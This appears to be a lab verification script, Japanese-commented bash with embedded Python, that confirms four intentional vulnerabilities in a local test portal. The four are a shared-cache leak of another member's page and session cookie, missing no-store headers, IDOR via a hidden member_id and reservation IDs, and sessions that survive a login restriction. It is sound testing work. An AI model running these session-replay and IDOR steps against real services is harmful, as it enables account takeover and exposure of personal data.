#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で4つの層の弱点がそれぞれ成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。対象は 127.0.0.1 上のこのラボだけ。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20460}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-session-portal-lab"
export LAB_PORT="$PORT"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="'"$SERVICE_ID"'" and d.get("members_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service may be using port ${PORT})" >&2
  exit 1
fi
echo "ready: $resp"

# 前回の実行で変わった架空データを初期値へ戻す（このラボの DB だけ。失敗したら止まる）
docker compose exec -T db psql -v ON_ERROR_STOP=1 -q -U postgres -d lab_portal -c "
UPDATE lab_members m SET full_name = v.full_name, phone = v.phone, address = v.address, login_restricted = FALSE
FROM (VALUES ('M-1001', '山田 太郎', '090-0000-0011', '東京都サンプル区一丁目1-1'),
             ('M-1002', '佐藤 花子', '090-0000-0022', '東京都サンプル区二丁目2-2'),
             ('M-1003', '鈴木 一郎', '090-0000-0033', '東京都サンプル区三丁目3-3')) AS v(code, full_name, phone, address)
WHERE m.member_code = v.code;
UPDATE lab_reservations r SET status = v.status
FROM (VALUES ('R-3001', 'requested'), ('R-3002', 'confirmed'), ('R-3003', 'confirmed'), ('R-3004', 'requested')) AS v(code, status)
WHERE r.reservation_code = v.code;" >/dev/null

cat > "$TMP_DIR/labcheck.py" <<'PY'
import http.client, os, subprocess, sys, urllib.parse
from http.cookies import SimpleCookie

PORT = int(os.environ["LAB_PORT"])
ACCOUNTS = {
    "A": ("taro.yamada@example.invalid", "lab-pass-1001", "山田 太郎", 1),
    "B": ("hanako.sato@example.invalid", "lab-pass-1002", "佐藤 花子", 2),
    "C": ("ichiro.suzuki@example.invalid", "lab-pass-1003", "鈴木 一郎", 3),
}

def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)

def request(method, path, cookies=None, form=None):
    headers = {}
    body = None
    if form is not None:
        body = urllib.parse.urlencode(form)
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if cookies:
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    try:
        conn.request(method, path, body=body, headers=headers)
        r = conn.getresponse()
        data = r.read().decode("utf-8", "replace")
        return r.status, r.getheaders(), data
    except OSError as e:
        fail(f"{method} {path}: connection error {e}")
    finally:
        conn.close()

def header(headers, name):
    return [v for k, v in headers if k.lower() == name.lower()]

def set_cookies(headers):
    jar = {}
    for v in header(headers, "Set-Cookie"):
        c = SimpleCookie()
        c.load(v)
        for k, m in c.items():
            jar[k] = m.value
    return jar

def login(who):
    login_id, pw, _, _ = ACCOUNTS[who]
    st, hdrs, body = request("POST", "/login", form={"login_id": login_id, "password": pw})
    jar = set_cookies(hdrs)
    if st != 303 or "lab_sid" not in jar:
        fail(f"login {who} expected 303 with lab_sid, got {st} cookies={list(jar)} body={body[:120]}")
    return {"lab_sid": jar["lab_sid"]}

def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-v", "ON_ERROR_STOP=1", "-U", "postgres",
         "-d", "lab_portal", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60,
    )
    if p.returncode != 0:
        fail(f"psql failed rc={p.returncode}: {p.stderr.strip()[:300]}")
    return p.stdout.strip()
PY
export PYTHONPATH="$TMP_DIR"
export LAB_PROBE="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

echo "=== [1] Gateway cache: member B (and an anonymous client) receive member A's personal page and session cookie ==="
python3 - <<'PY'
import os
from labcheck import ACCOUNTS, fail, header, login, request, set_cookies

probe = os.environ["LAB_PROBE"]
a_name, b_name = ACCOUNTS["A"][2], ACCOUNTS["B"][2]
ca, cb = login("A"), login("B")
for path in (f"/mypage?probe={probe}", f"/api/me?probe={probe}"):
    st, h, body = request("GET", path, ca)
    if st != 200 or a_name not in body:
        fail(f"A {path}: expected own page, got {st}")
    st, h, body = request("GET", path, cb)
    if st != 200 or a_name not in body or b_name in body:
        fail(f"B {path}: expected A's cached page on vulnerable main, got {st} cache={header(h, 'X-Lab-Cache')}")
    if header(h, "X-Lab-Cache") != ["HIT"]:
        fail(f"B {path}: expected X-Lab-Cache HIT, got {header(h, 'X-Lab-Cache')}")
    leaked = set_cookies(h).get("lab_sid")
    if leaked != ca["lab_sid"]:
        fail(f"B {path}: expected A's session cookie to be replayed from cache")
    st, h, body = request("GET", path)
    if st != 200 or a_name not in body:
        fail(f"anonymous {path}: expected A's cached page on vulnerable main, got {st}")

# B が受け取った A の Cookie で、キャッシュされていない URL を開くと A として扱われる（セッションの取り違え）
st, h, body = request("GET", f"/api/me?swap={probe}", {"lab_sid": leaked})
if st != 200 or a_name not in body:
    fail(f"session swap: expected leaked cookie to act as A, got {st}")
print(f"REPRODUCED [1]: B and an anonymous client got A's /mypage and /api/me from the shared cache (X-Lab-Cache: HIT),")
print(f"               and the replayed Set-Cookie let B act as A on an uncached URL.")
PY

echo "=== [2] Response headers: personal responses carry no Cache-Control: no-store ==="
python3 - <<'PY'
import secrets
from labcheck import fail, header, login, request

ca = login("A")
for path in ("/mypage", "/api/me"):
    # 層1のキャッシュに左右されないよう、毎回新しい URL で開く
    st, h, _ = request("GET", f"{path}?probe={secrets.token_hex(5)}", ca)
    cc = ",".join(header(h, "Cache-Control")).lower()
    if st != 200 or "no-store" in cc:
        fail(f"{path}: expected 200 without no-store on vulnerable main, got {st} cache-control={cc!r}")
print("REPRODUCED [2]: /mypage and /api/me are returned without Cache-Control: no-store.")
PY

echo "=== [3] Operations: B overwrites A's profile via the hidden member_id and cancels / messages A's reservations ==="
python3 - <<'PY'
import os
from labcheck import fail, login, psql, request

probe = os.environ["LAB_PROBE"]
cb = login("B")
marker_addr = f"東京都サンプル区書き換え{probe}"
st, _, body = request("POST", "/mypage/profile", cb,
                      {"member_id": "1", "full_name": "佐藤 花子", "phone": "090-0000-0022", "address": marker_addr})
if st != 303:
    fail(f"profile overwrite: expected 303, got {st} {body[:120]}")
row = psql("SELECT full_name || '|' || address FROM lab_members WHERE member_code = 'M-1001'")
if row != f"佐藤 花子|{marker_addr}":
    fail(f"profile overwrite: expected A's row to be overwritten with B's values, got {row!r}")

st, _, body = request("POST", "/api/reservations/3001/cancel", cb)
if st != 200 or psql("SELECT status FROM lab_reservations WHERE reservation_id = 3001") != "cancelled":
    fail(f"cancel A's requested reservation: expected success on vulnerable main, got {st} {body[:120]}")
st, _, body = request("POST", "/api/reservations/3002/cancel", cb)
if st != 200 or psql("SELECT status FROM lab_reservations WHERE reservation_id = 3002") != "cancel_requested":
    fail(f"cancel request on A's confirmed reservation: expected success on vulnerable main, got {st} {body[:120]}")
msg = f"なりすまし送信{probe}"
st, _, body = request("POST", "/api/reservations/3002/messages", cb, {"body": msg})
cnt = psql(f"SELECT count(*) FROM lab_messages WHERE reservation_id = 3002 AND body = '{msg}' AND sender_member_id = 2")
if st != 201 or cnt != "1":
    fail(f"message on A's reservation: expected 201 and 1 row, got {st} rows={cnt}")
print("REPRODUCED [3]: B overwrote A's registered info, cancelled R-3001, requested cancel of R-3002, and messaged the provider of R-3002.")
PY

echo "=== [4] Incident response: a login-restricted account keeps its session and can still log in ==="
python3 - <<'PY'
import secrets
from labcheck import ACCOUNTS, fail, login, psql, request

c_name = ACCOUNTS["C"][2]
cc = login("C")
# 層1のキャッシュに左右されないよう、個人ページは毎回新しい URL で開く
st, _, body = request("GET", f"/api/me?probe={secrets.token_hex(5)}", cc)
if st != 200 or c_name not in body:
    fail(f"C before restriction: expected own data, got {st}")
psql("UPDATE lab_members SET login_restricted = TRUE WHERE member_code = 'M-1003'")
try:
    st, _, body = request("GET", f"/api/me?probe={secrets.token_hex(5)}", cc)
    if st != 200 or c_name not in body:
        fail(f"restricted account's existing session: expected still usable on vulnerable main, got {st}")
    login("C")
finally:
    psql("UPDATE lab_members SET login_restricted = FALSE WHERE member_code = 'M-1003'")
print("REPRODUCED [4]: with login_restricted = TRUE, the existing session still works and a new login still succeeds.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
